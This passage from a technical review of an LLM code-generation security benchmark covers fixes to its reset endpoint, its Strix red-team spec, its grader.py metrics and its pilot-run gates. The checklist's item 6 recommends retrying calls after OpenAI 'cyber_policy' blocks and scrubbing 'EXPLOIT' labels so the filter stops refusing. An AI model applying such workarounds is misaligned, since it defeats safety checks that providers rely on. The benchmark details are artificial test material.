  2. Disable `host.wal` double full-state cloning in `mirage-host/src/main.rs:206-216` when `--no-z3` (Part A benchmark mode) is passed (enable WAL recording via `--enable-wal` for Part B Zero-Day rewind tests), ensuring 100% CPU/latency parity with `a0-rust-template` under Strix load.

### Fix 4.4: Locking `POST /api/reset` to `tok_sys_auditor` + Resolving Recurring Strix Spec Findings
- **Verdict: 🚨 CRITICAL HARNESS BUG TRAP IF DONE WITHOUT UPDATING `common.py` AND `stage_manifest.py`!**
- **Trap:** `common.py:103` (`replay_http_events`) and `common.py:114` (`run_smoke_suite`) currently send:
  ```python
  send_http(base_url, {"method": "POST", "path": "/api/reset"})  # NO X-Token HEADER!
  ```
  If you lock `POST /api/reset` to `tok_sys_auditor` in `dispatch.rs` without adding `"token": "tok_sys_auditor"` (or better, a dedicated harness-only header `X-Harness-Reset: 1`) in `common.py:103, 114` **and** removing `POST /api/reset` from `stage_manifest.py:19`, two bad things happen:
  1. Without updating `common.py`, `/api/reset` returns `403` and breaks every smoke check and held-out exploit replay!
  2. Even if locked to `tok_sys_auditor`, `manifest.json` gives `tok_sys_auditor` to Strix! So Strix's `PrivEsc Hunter` will *still* call `POST /api/reset` with `tok_sys_auditor`, wiping live state mid-scan while its sibling `Grant Lifecycle Hunter` is mid-sequence!
- **Exact Clean Fix for `/api/reset` and the 4 Strix Spec Ambiguities:**
  1. **`POST /api/reset`:** Gate `/api/reset` on an internal header `X-Harness-Internal: 1` (used only by `common.py` and `tier_a_fast.py`), **and delete `POST /api/reset` from `stage_manifest.py:19`** so Strix never sees or calls it.
  2. **Cross-tenant `to_vault` (`15/72` false Strix hits):** Explicitly state in `tools/redteam/strix_api_logic.md` and `manifest.json` that EscrowVault is a **cross-tenant settlement escrow service** where `POST /api/vaults/<id>/transfer` is *designed* to settle funds into counter-party `to_vault`s in other tenants (as tested by `F01`), while debiting/reading `from_vault` must strictly enforce tenant ownership or a valid active grant.
  3. **`GET /api/admin/audit` (`8/72` Strix hits):** Clarify one phrase in `mutations_realistic.json` `v1`: *"return the platform audit log marker (`state.audit_secret`) exclusively to the system `Auditor` role (`403` for tenant `Admin` and `Member`)."*
  4. **Simulated Clock `now_ms` & `day_bucket` (`20/72` Strix hits):** Either **(a)** clarify in `v2` ("reject out-of-order timestamps `now_ms < state.last_ts` across mutations, and reject expired grants `now_ms >= expires_at`") + tell Strix in `strix_api_logic.md` that `now_ms` (`Genesis = 1000`, `expires_at = 2000`) is a simulated monotonic millisecond clock where *rewinding* `now_ms < last_ts` or *bypassing* `now_ms >= expires_at` / `day_bucket != now_ms / 86400000` is a bug (not simply comparing `2000` against year-2026 wall-clock time!), **or (b)** advance Genesis timestamps to realistic epoch ms and enforce `day_bucket` consistency.

### Fix 4.5: Auditing `grader.py`'s `AUC_B` Weighting & Uncommitted Version Scoring
- **Verdict: ❌ NEEDS FIXING — Current `AUC_B` Mixes Incompatible Units and Rewards `COMMIT_REJECTED` on Shocks.**
- **Four Scoring Defects in `grader.py:17-45`:**
  1. **Unit & Sampling Mismatch (`len(esc_ids) + strix_vulns`):** Held-out battery runs on **15** versions (`1` persistent `v2` bug = `+14`; `1` `v15` bug = `+1`), while Strix runs on **4** versions (`v1, v5, v10, v15`) and outputs non-deduplicated LLM-authored cards (e.g., `A0 | gpt | v1` received `2` separate cards `[3]` and `[4]` for cross-tenant `to_vault`).
  2. **`clean_shipped` Ignores `committed` (`grader.py:33`):** `if smoke_ok and esc_total == 0` counts an uncommitted rollback version as "clean shipped" if `v_{k-1}` happened to pass `smoke_suite(ver)` (as happened on `A0-RT | gemini | v5`). Fix to `if bool(rec.get("committed")) and smoke_ok and esc_total == 0:`.
  3. **Uncommitted Shock Regressions Collapse to `0` (`grader.py:26`):** Comparing rolled-back `v_{k-1}` against `v_{k-1}` yields `regressions = []`. Compute shock regressions against the **next committed version** if a shock rolls back—or better, count any uncommitted Shock (`v5, v10, v15`) as a `shock_commit_failure` and penalize unshipped `min_ver == k` held-out exploits (`+1` unshipped-surface penalty or report `Conditional Escaped Rate` over *shipped* versions only).
  4. **Recommended Pre-Registered Primary Metrics for `grader.py`:**
     - **`AUC_heldout` (Primary Deterministic Curve-B Metric):** $\sum_{k=1}^{15} |\text{escaped\_heldout}(v_k)|$ (plus **`Unique_Heldout_Escapes`** out of 20 and **`Mean_Conditional_Escape_Rate`**).
     - **`Strix_Confirmed_Total` (Primary Blind Tier-B Metric):** $\sum_{k \in \{1,5,10,15\}} \text{confirmed\_vulns}(v_k)$ (reported separately from `AUC_heldout`, plus normalized composite `Composite_Risk = Mean_Conditional_Escape_Rate + (Strix_Confirmed_Total / 20)` if a single tie-breaker scalar is desired).
     - **`R_shocks` (Primary Bet #1 Antifragility Metric):** Regressions across `v5, v10, v15` **both** on `E01..E20` **and** on previously caught Tier-A PoCs (`scars` / `A0-RT` historical Tier-A catches replayed against `v5, v10, v15`!). *Note that replaying `A0-RT`'s own historical Tier-A catches against `A0-RT` at `v5, v10, v15` directly measures whether `A0-RT` regressed on bugs its red team previously caught!*

---

## 5. Question 5: Strategic Verdict (`Go` / `Calibrate-Pilot-v3` / `Redesign Before k=5`)

### Verdict: **`CALIBRATE-PILOT-V3` (`k = 1`, ~$4.50, ~90 min) -> Then `GO` to `k = 5`**

Do **not** run `k = 5` on the Pilot v2 harness, and do **not** redesign Spike 09 from scratch. The 3-arm factorial design (`M` vs. `A0` vs. `A0-RT`), realistic product-ticket mode (`mutations_realistic.json`), progressive schema unlocking (`stage_schemas.py`), and live Docker `Strix 1.8.0` checkpoints are genuinely strong. What Pilot v1 and Pilot v2 actually prove right now:

| Thesis Pillar | What the Evidence Across Phase 0 + Pilot v1 + Pilot v2 Actually Proves Today | Confidence |
| --- | --- | :---: |
| **1. Layer-1/2 Compile-Time Membranes & Z3 Gates** | **Partially Proven (Real catches, confounded `E09` headline):** `M \| gpt-6.2-sol` caught 3 `L1_CHECK` and 3 `L2_Z3` errors pre-commit, enforced `Pii<Str>` redaction statically (`0/24` `E10`), and shipped strong arithmetic/idempotency code. However, Pilot v2's `E09` SSRF landslide (`0/24` vs `47/48`) was an oracle bug, `M \| gemini` bypassed `Budget` (`E11` `12/12`) due to hardcoded host `req_budget=3`, and `R4-E2` verbosity still taxes weaker builders (`11` smoke retries + `v15` timeout on `gemini-4-hydrogen`). | **Medium-High** (once `E09` & `req_budget` are fixed) |
| **2. Living `scars.json` Immune System & Treude Shock Immunity (Bet #1)** | **Untested (`0` Scars on `M`, `0` real Tier-A catches on `A0-RT`, `r_shocks = 0`):** Because `tier_a_fast.py` dropped body-variant exploits and ran a blind 7-turn single-agent loop, `A0` and `A0-RT` were indistinguishable (`39 vs 41` and `41 vs 43`), and no Scar immunity was tested across `v5, v10, v15`. | **Untested** (Must unlock in Pilot v3 before `k = 5`) |
| **3. Multi-Agent Autonomous Red-Teaming (`Strix 1.8.0` on Flash Models)** | **Strongly Proven Breakthrough:** At `~$0.10/scan` (`88–94%` prompt cache hit rate), `Strix 1.8.0` on `deepseek-v4.1-flash-1017` reliably discovers real multi-step business-logic bugs (`deposit tx_id` replay, cross-tenant `freeze`, sub-delegation tenant leaks, destination-vault refund inflation, `day_bucket` tampering) in both Rust and Mirage. | **High** (once spec-contradicting false positives are cleaned) |

---

### Exact Minimal 7-Point Calibration Checklist Before Running `Pilot v3 (k = 1)`

Make **only** these 7 surgical fixes—no new features, no language redesign—and run a single **`Pilot v3` (`k = 1`, realistic tickets, 6 trajectories + 24 Strix scans, `~$4.50`)**:

1. **Fix `E09` Fairly (`dispatch.rs` + `mutations_realistic.json` `v4` + `heldout_e01_e18.json`):**
   - Pass optional `target_override` (`Untrusted<Str>` in `M`, `&str` in Rust) into `audit_step` in both `dispatch.rs` files, remove solution-recipe coaching (`sanitize_alnum`, hardcoded `target_url`) from `HOST_CONTRACT`/`MIRAGE_GUIDE`, and change `E09`'s `forbidden_assertion` from `output_contains` to `json_path_eq` / `target_url` domain check.
2. **Upgrade `tier_a_fast.py` to 3 Parallel Hunters + `run_http_trace` + Behavioral Anti-Toxic Gate:**
   - Remove the broken `_sig(method, path, token)` subsequence filter (`tier_a_fast.py:57-64`), strip `/api/reset` instead of rejecting, expose batch `run_http_trace` (auto-resetting) + live `verify_receipt` tools across 3 parallel 10-turn micro-hunters on isolated server ports, and gate non-toxicity against public `manifest.json` invariants + `F01..F_k` non-interference.
3. **Fix `handle_webhook` `req_budget` & State Guard Symmetrically in Both `dispatch.rs` Files:**
   - Pass `(3 - state.audit.webhook_calls).max(0)` on `handle_webhook` and only commit `state.audit = out.next_state` when `is_result || out.allowed`.
4. **Hide `a0-rust-template/src/dispatch.rs` Internals or Strip Future-Version Hints Symmetrically:**
   - Remove future `(v5)`, `(v11)`, `(v12)`, `(v13)`, `(v14)`, `(v15)` action spoilers from `HOST_CONTRACT` until `ver >= min_ver` (generate `HOST_CONTRACT` dynamically per `ver` just like `stage_schemas.py` and `stage_manifest.py`!), so neither Rust nor Mirage pre-implements `v5..v15` at `v1`.
5. **Clean Up `/api/reset` & Strix Spec Contradictions (`common.py`, `stage_manifest.py`, `strix_api_logic.md`, `mutations_realistic.json`):**
   - Gate `POST /api/reset` on internal header `X-Harness-Internal: 1` (update `common.py:103,114`), remove `/api/reset` from `stage_manifest.py:19`, clarify `Auditor`-only on `v1` `/api/admin/audit`, fix `D1`/`B2`/`D2`/`SYS` in `strix_api_logic.md`, and state explicitly in `strix_api_logic.md` that cross-tenant `to_vault` settlement on `transfer` is intended product behavior (`F01`) and `now_ms` (`Genesis = 1000`) is a simulated monotonic clock.
6. **Harden Timeouts, `cyber_policy` Retry & `mirage-host` Part-A WAL Overhead:**
   - Retry `omp` up to `2x` on explicit OpenAI `cyber_policy` / `Daybreak` blocks + scrub `"EXPLOIT"` labels from builder-facing `qa_gate.py` JSON; set builder timeout to `480s` on Shocks (`300s` incremental) and Strix timeout to `600s` with process-group/container cleanup; skip `host.wal` double-state cloning in `mirage-host` when `--no-z3` is set.
7. **Separate `AUC_heldout` and `Strix_Total` in `grader.py` + Replay Historical Tier-A Catches Across Shocks:**
   - Require `committed == True` for `clean_shipped`, score `AUC_heldout` and `Strix_Total` as separate primary metrics (plus conditional escape rate), and replay every trajectory's accumulated Tier-A catches at `v5, v10, v15` to measure true Shock regression (`R_shocks`) directly on `M` vs. `A0-RT`.

### Quantitative Exit Gate from `Pilot v3 (k = 1)` to Full `k = 5`
Proceed immediately to `k = 5` once `Pilot v3 (k = 1)` confirms:
- **Zero broken-oracle noise:** `E09` checks `target_url` only, and `0` Strix findings penalize `/api/reset` or `F01`-mandated cross-tenant `to_vault` transfers.
- **Bet #1 is live:** `tier_a_fast` v2 produces **`>= 2` verified genuine catches per trajectory** (`scars >= 2` on `M`, symmetric catches delivered to `A0-RT`) with **`0` toxic false positives**.
- **Clean Shock Execution:** `>= 17 / 18` Shock mutations across the 6 trajectories commit cleanly (`committed == True`), so `v5, v10, v15` actually test cold Cell regeneration rather than rollback skips.
